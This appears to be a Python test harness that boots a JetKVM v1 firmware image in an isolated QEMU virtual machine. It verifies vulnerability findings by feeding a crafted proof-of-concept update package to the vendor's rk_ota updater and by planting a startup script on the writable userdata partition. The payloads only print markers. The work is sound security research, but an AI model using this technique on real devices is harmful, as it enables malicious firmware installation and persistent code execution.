#!/usr/bin/env python3
"""Boot the JetKVM v1 (B04-27) system image in qemu-system-arm (-M virt, Debian armmp kernel, TCG) and
drive its serial root shell.  The vendor userland (busybox init -> /etc/inittab -> rcS -> RkLunch.sh)
runs unmodified; only the lab block devices are mapped onto the partition names the vendor scripts use.

usage: run_vm.py --work <_work dir> --mode flash|boot --out <log dir> [--root <root image>]

  flash : root = system-copy.img (vendor image), plus stand-in disks
          /dev/vdc -> system_a, /dev/vdd -> system_b, /dev/vde -> misc.
          Runs the vendor updater:
              rk_ota --misc=update --tar_path=/root/poc/update_ota_poc.tar --partition=system
  boot  : root = the disk that was flashed in `flash` mode (--root), i.e. a reboot into that slot.

Everything written goes to <log dir> and to the scratch disks inside <_work dir>.
"""
import argparse
import datetime
import json
import os
import re
import select
import shlex
import signal
import subprocess as sp
import sys
import time
from pathlib import Path

SYSTEM_IMG_BYTES = 49713152  # size of system.img inside update_ota.tar


def now():
    return datetime.datetime.now().astimezone().isoformat(timespec="seconds")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--work", required=True)
    ap.add_argument("--mode", choices=["flash", "boot"], required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--root", help="root disk image for --mode boot")
    ap.add_argument("--kernel", default=str(Path.home() / "datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp"))
    ap.add_argument("--maxw", type=int, default=300, help="seconds to wait for a long guest command")
    a = ap.parse_args()
    work, out = Path(a.work), Path(a.out)
    out.mkdir(parents=True, exist_ok=True)
    kernel = Path(a.kernel)

    if a.mode == "flash":
        disks = [("lab0", work / "system-copy.img"), ("lab1", work / "userdata.img"),
                 ("labA", work / "slot_a.img"), ("labB", work / "slot_b.img"), ("labM", work / "misc.img")]
    else:
        root = Path(a.root) if a.root else work / "slot_b.img"
        disks = [("lab0", root), ("lab1", work / "userdata.img"), ("labM", work / "misc.img")]
    for _, p in disks:
        if not p.is_file():
            sys.exit(f"missing disk {p}")

    # no host port forwarding: the VM has no network service, slirp is restricted (guest cannot
    # reach the host or the internet); the NIC only exists because the vendor init brings up eth0
    cmd = ["qemu-system-arm", "-name", f"B04-27-{a.mode}", "-machine", "virt", "-cpu", "cortex-a15",
           "-smp", "1", "-m", "768M", "-accel", "tcg", "-nodefaults", "-no-user-config", "-display", "none",
           "-monitor", "none", "-serial", "stdio", "-no-reboot",
           "-kernel", str(kernel), "-initrd", str(work / "disk.cpio.gz"),
           "-append", "console=ttyAMA0,115200 earlycon=pl011,mmio32,0x09000000 loglevel=7 rdinit=/qemu-preinit panic=-1 "
                      f"labdisks={len(disks)} pocpkg={1 if a.mode == 'flash' else 0}",
           "-netdev", "user,id=net0,restrict=on,ipv6=off", "-device", "virtio-net-device,netdev=net0"]
    for idx, (tag, p) in enumerate(disks):
        cmd += ["-drive", f"file={p},if=none,id=d{idx},format=raw", "-device", f"virtio-blk-device,drive=d{idx},serial={tag}"]
    (out / "qemu.cmd").write_text(shlex.join(cmd) + "\n")

    log = (out / "console.log").open("wb", buffering=0)
    tx = (out / "serial-input.txt").open("wb", buffering=0)
    err = (out / "qemu.stderr").open("wb", buffering=0)
    buf = bytearray()
    meta = dict(mode=a.mode, start=now(), disks={t: str(p) for t, p in disks})

    def pump(duration, pat=None, offset=0):
        end = time.monotonic() + duration
        while True:
            if pat:
                m = re.search(pat, buf[offset:], re.M)
                if m:
                    return offset + m.start(), offset + m.end()
            left = end - time.monotonic()
            if left <= 0:
                return None
            if not select.select([vm.stdout], [], [], left)[0]:
                if vm.poll() is not None:
                    return None
                continue
            data = os.read(vm.stdout.fileno(), 65536)
            if not data:
                return None
            log.write(data)
            buf.extend(data)

    def send(line):
        assert "\n" not in line and len(line) < 200, line
        data = (line + "\n").encode()
        tx.write(data)
        vm.stdin.write(data)
        vm.stdin.flush()

    def capture(name, command, timeout=20):
        offset = len(buf)
        tag = name.replace(".", "_")
        send(f"echo __BEGIN_{tag}__; {command}; echo __END_{tag}__")
        first = pump(15, rb"^__BEGIN_" + tag.encode() + rb"__\r?\n", offset)
        if not first:
            raise RuntimeError(f"no start marker for {name}")
        last = pump(timeout, rb"^__END_" + tag.encode() + rb"__\r?\n", first[1])
        if not last:
            raise RuntimeError(f"no end marker for {name} (timeout {timeout}s)")
        raw = bytes(buf[first[1]:last[0]])
        (out / name).write_bytes(raw)
        return raw

    def stop(sig, frame):
        raise SystemExit(128 + sig)

    for sig in (signal.SIGHUP, signal.SIGTERM, signal.SIGINT):
        signal.signal(sig, stop)
    vm = sp.Popen(cmd, stdin=sp.PIPE, stdout=sp.PIPE, stderr=err, bufsize=0, start_new_session=True)
    meta["pid"] = vm.pid
    try:
        if not pump(120, rb"^# "):
            raise RuntimeError("serial root prompt not observed")
        meta["shell_at"] = now()
        pump(8)
        send("stty -echo; export PS1=''")
        pump(1)
        cap = lambda n, c, t=20: meta.setdefault("captured", []).append(n) or capture(n, c, t)
        cap("identity.txt", "cat /version; uname -a; id; cat /proc/1/comm")
        cap("vendor_app.txt", "ls -l /userdata/jetkvm/bin/ 2>&1; ls -l /usr/bin/rk_ota; cat /tmp/poc_marker 2>&1")
        if a.mode == "flash":
            cap("labdev.txt", "ls -l /dev/vd*; ls -l /dev/mmcblk0p8 /dev/mmcblk0p10")
            cap("byname_before.txt", "ls -l /dev/block/by-name/")
            # virtio-mmio probes the disks in reverse creation order: map by the QEMU serial tag
            # that preinit printed ([lab] /dev/vdX serial=labY)
            tagdev = {m.group(2).decode(): m.group(1).decode() for m in re.finditer(rb"\[lab\] (/dev/vd[a-z]) serial=(lab\w+)", bytes(buf))}
            meta["tagdev"] = tagdev
            if not {"labA", "labB", "labM"} <= set(tagdev):
                raise RuntimeError(f"lab disks not identified: {tagdev}")
            cap("labmap.txt", "for d in /sys/block/vd*; do echo \"$d $(cat $d/serial)\"; done")
            send(f"ln -sf {tagdev['labA']} /dev/block/by-name/system_a; ln -sf {tagdev['labB']} /dev/block/by-name/system_b; "
                 f"ln -sf {tagdev['labM']} /dev/block/by-name/misc")
            assert len(f"ln -sf {tagdev['labA']} /dev/block/by-name/system_a; ln -sf {tagdev['labB']} /dev/block/by-name/system_b; ln -sf {tagdev['labM']} /dev/block/by-name/misc") < 200
            pump(1)
            cap("byname.txt", "ls -l /dev/block/by-name/system_a /dev/block/by-name/system_b /dev/block/by-name/misc")
            cap("misc_before.txt", "rk_ota --misc=display; echo \"rk_ota rc=$?\"")
            cap("poc_input.txt", "ls -l /root/poc/; ls -ld /mnt/sdcard/rk_update 2>&1")
            # second PoC path (static finding #3): a script dropped on the writable userdata partition
            send("mkdir -p /userdata/init.d; printf '#!/bin/sh\\necho [PoC-B04-27-ud] /userdata/init.d/S01poc executed as uid='$(id -u)'\\n' > /userdata/init.d/S01poc")
            pump(1)
            cap("userdata_poc.txt", "chmod 755 /userdata/init.d/S01poc; ls -l /userdata/init.d/; cat /proc/mounts | grep ' /userdata '")
            # --misc=update is the handler that consumes --tar_path (rk_ota 0x15718):
            #   tar -xf <tar_path> -C /mnt/sdcard/rk_update -> per-partition write -> new A/B slot state
            raw = cap("flash.txt", "rk_ota --misc=update --tar_path=/root/poc/update_ota_poc.tar --partition=system; echo \"rk_ota rc=$?\"", a.maxw)
            m = re.search(rb"rk_ota rc=(\d+)", raw)
            meta["rk_ota_rc"] = m.group(1).decode() if m else None
            if b"Unpack" in raw and b"failed" in raw:
                cap("flash_retry.txt", "mkdir -p /mnt/sdcard/rk_update; rk_ota --misc=update --tar_path=/root/poc/update_ota_poc.tar --partition=system; echo \"rk_ota rc=$?\"", a.maxw)
            cap("unpacked.txt", "ls -l /mnt/sdcard/rk_update/ 2>&1")
            cap("misc_after.txt", "rk_ota --misc=display; echo \"rk_ota rc=$?\"")
            cap("slot_md5.txt", f"head -c {SYSTEM_IMG_BYTES} /dev/block/by-name/system_a | md5sum; head -c {SYSTEM_IMG_BYTES} /dev/block/by-name/system_b | md5sum", 180)
        else:
            cap("poc_boot.txt", "cat /tmp/poc_marker 2>&1; ls -l /etc/init.d/S19poc; mount | grep ' / '; cat /version; ls -l /userdata/init.d/")
        meta["console_bytes_before_poweroff"] = len(buf)
        send("sync; poweroff -f")
        meta["poweroff_at"] = now()
        end = time.monotonic() + 60
        while vm.poll() is None and time.monotonic() < end:
            pump(5)
    except BaseException as exc:
        meta["error"] = repr(exc)
    finally:
        for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT):
            signal.signal(sig, signal.SIG_IGN)
        if vm.poll() is None:
            vm.terminate()
            try:
                vm.wait(timeout=8)
            except sp.TimeoutExpired:
                vm.kill()
                vm.wait()
        while True:
            chunk = vm.stdout.read(65536)
            if not chunk:
                break
            log.write(chunk)
            buf.extend(chunk)
        log.close()
        tx.close()
        err.close()
        text = bytes(buf).decode("latin1")
        meta["qemu_exit"] = vm.returncode
        meta["end"] = now()
        meta["poc_marker_lines"] = [l.strip() for l in text.splitlines() if "PoC-B04-27" in l and "echo" not in l][:6]
        meta["rk_ota_lines"] = [l.strip() for l in text.splitlines() if "RECOVERY" in l][:60]
        (out / "result.json").write_text(json.dumps(meta, indent=2) + "\n")
        print(json.dumps(meta, indent=2))
    # harness failure only; the verdict is read from the captured guest output, not from this code
    sys.exit(1 if meta.get("error") else 0)


if __name__ == "__main__":
    main()
